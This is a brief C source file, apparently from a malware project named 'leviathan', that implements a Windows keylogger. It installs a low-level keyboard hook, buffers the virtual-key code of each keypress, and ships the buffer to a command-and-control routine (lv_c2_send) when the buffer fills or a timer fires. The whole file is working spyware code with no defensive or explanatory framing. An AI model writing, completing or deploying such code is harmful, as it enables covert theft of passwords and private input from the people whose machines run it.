#include "../include/leviathan.h"
static HHOOK g_kh=NULL;static u8 g_kb[4096];static u32 g_kp=0;
LRESULT CALLBACK dx_kb_proc(int n,WPARAM w,LPARAM l){if(n>=0&&w==WM_KEYDOWN){KBDLLHOOKSTRUCT*kb=(KBDLLHOOKSTRUCT*)l;if(g_kp<4095)g_kb[g_kp++]=(u8)kb->vkCode;if(g_kp>3000||(GetTickCount64()%60000<100)){lv_c2_send(g_kb,g_kp);g_kp=0;}}return CallNextHookEx(g_kh,n,w,l);}
void dx_keylogger(void){g_kh=SetWindowsHookExA(WH_KEYBOARD_LL,dx_kb_proc,GetModuleHandleA(0),0);MSG m;while(GetMessageA(&m,0,0,0)){TranslateMessage(&m);DispatchMessageA(&m);}}
